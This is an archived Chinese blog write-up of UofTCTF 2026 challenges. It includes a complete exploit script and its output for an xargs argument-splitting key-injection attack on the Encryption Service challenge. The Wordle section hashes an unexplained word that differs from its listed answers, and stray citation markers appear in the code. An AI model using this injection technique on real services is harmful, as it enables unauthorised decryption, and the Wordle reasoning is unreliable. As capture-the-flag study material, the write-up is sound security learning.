---
title: UoftCTF2026
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/01/16/uoftctf2026
published_at: '2026-01-16'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: UoftCTF2026 当时正直期末周，看了OSINT的倒数第二题3小时没做出来…
license: 版权归原作者所有
content_hash: sha256:4444a5ff17c423c7b64f8c56acbe886af4f2c972d8fde672603add069ffb830e
---

> **原文标题**：UoftCTF2026
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/01/16/uoftctf2026>
> **发布日期**：2026-01-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2026年1月16日2026年1月16日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# UoftCTF2026

当时正直期末周，看了OSINT的倒数第二题3小时没做出来就润了，那么接下来就开始吧,fun play.

Note: Misc and web or resvere only.This is a ink of offical UoftCTF2026 :[UofTCTF/uoftctf-2026-chals-public: Challenge handouts, source code, and solutions for UofTCTF 2026](https://github.com/UofTCTF/uoftctf-2026-chals-public)

# [Sanity Check](https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/sanity-check)

Just join the discord chanle you will get the welcom flag.

```bash
1556/1736   Misc
```

# [Reverse Wordle](https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/reverse-wordle)

```bash
description: |
  My friend said they always use the same starting word, can you help me find out what it is?

  Submit the sha256 hash of the ALL CAPS word wrapped in the flag format uoftctf{...}

  Author: janky
```

The ink for addtion :https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/reverse-wordle/dist/chall.txt

The content of this addtion :

```txt
Wordle 1 3/6*

⬛⬛🟨⬛🟨
⬛🟨⬛🟩🟩
🟩🟩🟩🟩🟩

Wordle 67 4/6*

🟨⬛⬛⬛⬛
⬛🟩⬛🟩⬛
🟩🟩🟩🟩⬛
🟩🟩🟩🟩🟩

Wordle 1,336 6/6*

⬛⬛⬛🟨⬛
⬛⬛🟨⬛⬛
⬛🟩⬛⬛⬛
⬛🟩⬛⬛🟨
🟩🟩🟩🟩⬛
🟩🟩🟩🟩🟩
```

我尝试搜索关键词“wordle”，发现这是一个游戏，这是游戏规则：

![image-20260114135749615](https://kaliyizhong.oss-cn-beijing.aliyuncs.com/UoftCTF2026/%E5%B1%8F%E5%B9%95%E6%88%AA%E5%9B%BE%202026-01-14%20135738.png)

所以这道题就是要求把符合要求的单词还原，点击连接查表[Wordle今日答案(每天更新)、考古題庫](https://www.stockq.org/life/wordle-history.php)

1.[REBUT](https://www.stockq.org/life/wordle/2021/0620.php)

2.[CRASS](https://www.stockq.org/life/wordle/2021/0825.php)

3.[FIERY](https://www.stockq.org/life/wordle/2025/0214.php)

纠正，第三个1336的单词不对，参考这个文章的答案[‘Wordle’ Today #1,336 Hints and Answer for Friday, February 14 Game – Newsweek](https://www.newsweek.com/wordle-1336-hints-clues-answer-friday-february-14-game-2030646?utm_source=chatgpt.com)

所以最后的单词就是：`REBUT CRASS DITTY`

Final EXP:

```python
echo -n "SQUIB" |shasum -a 256
```

`64b28ded00856c89688f8376f58af02dc941535cbb0b94ad758d2a77b2468646`

# [Encryption Service](https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/encryption-service)

```bash
description: |-
  We made an encryption service. We forgot to make the decryption though. As compensation we are giving free encrypted flags
描述：
我们开发了一个加密服务，但却忘了开发解密功能。​​作为补偿，我们免费提供加密后的标志。
  `nc {{ IP }} 5000`
```

附件连接：https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/encryption-service/dist/encryption-service.zip

附件当中的python文件：

```python
#!/usr/local/bin/python3

import sys
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad

def main():
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <hex_key> <plaintext...>")
        sys.exit(1)

    # arg1 = hex key
    key_hex = sys.argv[1]
    try:
        key = bytes.fromhex(key_hex)
    except ValueError:
        print("Invalid hex key")
        sys.exit(1)

    if len(key) != 16:
        sys.exit(1)

    # arg2..N = plaintext
    pt = "\n".join(sys.argv[2:]).encode()

    iv = get_random_bytes(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)

    ct = cipher.encrypt(pad(pt, AES.block_size))

    print(iv.hex() + ct.hex())

if __name__ == "__main__":
    main()
```

这一段是对输入内容进行加密，来看看run.sh部分，run.sh:

```bash
#!/bin/sh

OUTFILE="/tmp/input.txt"

head -c 16 /dev/urandom | od -An -tx1 | tr -d ' ' > "$OUTFILE"

echo "Welcome to the encryption service"
echo "Please put in all your plaintexts"
echo "End with EOF"

while true; do
    read -r line

    if [ "$line" = "EOF" ]; then
        break
    fi

    echo "$line" >> "$OUTFILE"
done

echo "As a bonus we will also encrypt the flag for you"

cat /flag.txt >> "$OUTFILE"

echo "Here is the encryption."
echo "$(cat "$OUTFILE" | xargs /app/enc.py)"
```

这一块前面都是简单文件处理，在输入我们的“字符”并以EOF结束之后，会同时反会加密的字符和flag，所以直接解密即可，但是不知道密钥，在：

```python
 iv = get_random_bytes(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
```

可知密钥是随机生成的，所以直接解密这一块走不通。所以真正的漏洞是：当输入的字符足够多，能触发xargs的“多次调用”，而在enc.py当中有一段：enc.py 的规则是：

```
argv[1] = key
argv[2:] = plaintext
```

触发多次调用就给了我们自定义key的机会，以至于能解密flag。所以接下来就是**xargs 命令行参数注入/截断**

什么是xargs?[Linux xargs 命令 | 菜鸟教程](https://www.runoob.com/linux/linux-comm-xargs.html)

## xargs 什么时候会「多次调用」？

> **当“参数总长度”超过系统限制时，xargs 会自动拆分执行**

这个限制来自 Linux 的 `ARG_MAX`：

```
getconf ARG_MAX
```

常见值：

- ≈ **2 MB（2097152 字节）**

所以paylaod的结构就是：

<垃圾内容><自定义的密钥>

最后的EXP:

```python
import socket, time, re, binascii
from Crypto.Cipher import AES

HOST = "127.0.0.1"
PORT = 5000
KNOWN_KEY_HEX = "00112233445566778899aabbccddeeff"  # 已知16字节密钥（32个hex字符）
KNOWN_KEY_BYTES = binascii.unhexlify(KNOWN_KEY_HEX)

# 1. 连接到服务
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(5)
sock.connect((HOST, PORT))

# 接收欢迎消息或提示
welcome = sock.recv(1024)
# 如果服务提示“End with EOF”，打印提示（可选）
print(welcome.decode(errors="ignore"))

# 2. 构造填充payload并发送（分批发送避免超时）
padding = "A " * 65500  # 大约131000字节的填充:contentReference[oaicite:22]{index=22}
payload = padding + KNOWN_KEY_HEX
# 分批发送payload数据
chunk_size = 4096
payload_bytes = payload.encode()
for i in range(0, len(payload_bytes), chunk_size):
    chunk = payload_bytes[i:i+chunk_size]
    sock.sendall(chunk)
    # 可适当延时
    time.sleep(0.1)
# 发送结束标志 EOF
sock.sendall(b"\nEOF\n")

# 3. 接收完整输出并关闭连接
data = b""
try:
    # 持续接收直到超时或连接关闭
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    # 超时则认为接收完毕
    pass
sock.close()

output = data.decode(errors="ignore")
# 提取所有长hex串（64位及以上）:contentReference[oaicite:23]{index=23}
hex_blocks = re.findall(r"[0-9A-Fa-f]{64,}", output)
if len(hex_blocks) < 1:
    raise Exception("未找到密文输出，请检查服务响应。")
# 如触发了拆分，最后一块应为flag密文；如未拆分则只有一块输出（此种情况攻击未成功）
flag_block_hex = hex_blocks[-1]
print(f"Captured hex block: {flag_block_hex}")

# 将hex拆分为 IV 和 密文(ct)
iv_hex = flag_block_hex[:32]
ct_hex = flag_block_hex[32:]
iv = binascii.unhexlify(iv_hex)
ct = binascii.unhexlify(ct_hex)

# 4. 使用已知密钥解密
cipher = AES.new(KNOWN_KEY_BYTES, AES.MODE_CBC, iv)
decrypted = cipher.decrypt(ct)

# 可选：验证PKCS#7填充正确性
pad_len = decrypted[-1]
if 1 <= pad_len <= AES.block_size:
    if decrypted[-pad_len:] != bytes([pad_len]) * pad_len:
        # 填充不正确，说明密钥不对或数据损坏
        raise Exception("解密结果填充无效，可能密钥不正确或攻击未成功。")

# 去除填充并解码明文
plaintext = decrypted[:-pad_len].decode('utf-8', errors='ignore')

# 5. 提取并打印 flag
match = re.search(r"uoftctf\{[^}]+\}", plaintext)
if match:
    flag = match.group(0)
    print("[+] 解密成功，提取到 flag:", flag)
else:
    print("[-] 未能在明文中找到 flag，请检查攻击是否成功。")
```

```bash
┌──(.venv)─(kali㉿kali)-[~/Desktop/temp_flie]
└─$ /home/kali/Desktop/temp_flie/.venv/bin/python /home/kali/Desktop/temp_flie/exp.py
Welcome to the encryption service
Please put in all your plaintexts
End with EOF

Captured hex block: 71abf7fa17b4926c7f7440e462ad85bf2c40258d8934e73ee53d9fe1b39c12099ce2ff89411f1fa34014b77a1317c235cc925b66306482252ee7976e027aa00e
[+] 解密成功，提取到 flag: uoftctf{x4rgs_d03sn7_run_in_0n3_pr0c3ss}
```

uoftctf{x4rgs_d03sn7_run_in_0n3_pr0c3ss}

漏洞：xargs 命令行参数注入/截断

# [Guess The Number](https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/guessthenumber)

```bash
name: "Guess The Number"
author: "White"
category: Misc
description: |-
  Guess my super secret number

  `nc {{ IP }} 5000`

  Author: White
value: 500
type: dynamic
```

这是附件[guess.zip](https://github.com/UofTCTF/uoftctf-2026-chals-public/blob/main/guessthenumber/dist/guess.zip)

chall.py:

```python
#!/usr/local/bin/python3
import random
from ast import literal_eval

MAX_NUM = 1<<100
QUOTA = 50

def evaluate(exp, x):
    if isinstance(exp, int) or isinstance(exp, bool):
        return exp
    if isinstance(exp, str):
        if exp == 'x':
            return x
        else:
            raise ValueError("Invalid variable")
    if not isinstance(exp, dict):
        raise ValueError("Invalid expression")

    match exp['op']:
        case "and":
            return evaluate(exp['arg1'], x) and evaluate(exp['arg2'], x)
        case "or":
            return evaluate(exp['arg1'], x) or evaluate(exp['arg2'], x)
        case ">":
            return evaluate(exp['arg1'], x) > evaluate(exp['arg2'], x)
        case ">=":
            return evaluate(exp['arg1'], x) >= evaluate(exp['arg2'], x)
        case "<":
            return evaluate(exp['arg1'], x) < evaluate(exp['arg2'], x)
        case "<=":
            return evaluate(exp['arg1'], x) <= evaluate(exp['arg2'], x)
        case "+":
            return evaluate(exp['arg1'], x) + evaluate(exp['arg2'], x)
        case "-":
            return evaluate(exp['arg1'], x) - evaluate(exp['arg2'], x)
        case "*":
            return evaluate(exp['arg1'], x) * evaluate(exp['arg2'], x)
        case "/":
            return evaluate(exp['arg1'], x) // evaluate(exp['arg2'], x)
        case "**":
            return evaluate(exp['arg1'], x) ** evaluate(exp['arg2'], x)
        case "%":
            return evaluate(exp['arg1'], x) % evaluate(exp['arg2'], x)
        case "not":
            return not evaluate(exp['arg1'], x)

wins = 0
x = random.randint(0, MAX_NUM)
for i in range(QUOTA):
    expression = literal_eval(input(f"Input your expression ({i}/{QUOTA}): "))
    if bool(evaluate(expression, x)):
        print("Yes!")
    else:
        print("No!")

guess = int(input("Guess the number: "))
if guess == x:
    print("Yay you won! Here is the flag: ")
    print(open("flag.txt", 'r').read())
else:
    print("Wrong. Good luck next time.")
```

持续更新中

[UoftCTF2026](https://grrchmy.cn/2026/01/16/uoftctf2026/)
<https://grrchmy.cn/2026/01/16/uoftctf2026/>

作者
:   清屿

发布于
:   2026年1月16日

更新于
:   2026年1月16日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#UofTCTF](https://grrchmy.cn/tag/uoftctf/)
